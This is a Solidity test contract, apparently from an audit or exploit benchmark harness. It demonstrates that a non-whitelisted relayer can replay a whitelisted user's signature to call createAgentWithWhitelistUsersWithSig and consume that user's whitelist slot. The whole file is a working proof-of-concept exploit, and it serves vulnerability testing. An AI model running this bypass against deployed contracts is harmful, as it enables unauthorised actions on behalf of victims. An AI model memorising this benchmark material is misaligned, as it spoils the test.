// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L10_r1 is ExhibitHarness {
    address internal signer;
    uint256 internal tokenId;
    bytes32 internal pid;
    string internal proposal;
    string internal url;
    bytes internal sig;

    function _setup() private {
        uint256 pk = 0xA11CE;
        signer = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        tokenId = 1;
        nft.mint(signer, tokenId);
        blueprint.addWhitelistAddress(signer);

        pid = keccak256("lane10-project");
        proposal = "proposal";
        url = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _attacker(address(0xBEEF));
        _setup();

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsersWithSig.selector,
            pid,
            proposal,
            address(0),
            url,
            tokenId,
            sig
        );

        bool ok = _bypass("nonWhitelistedRelayerCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 2, "whitelist not consumed");
        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "no deployment request");
    }
}
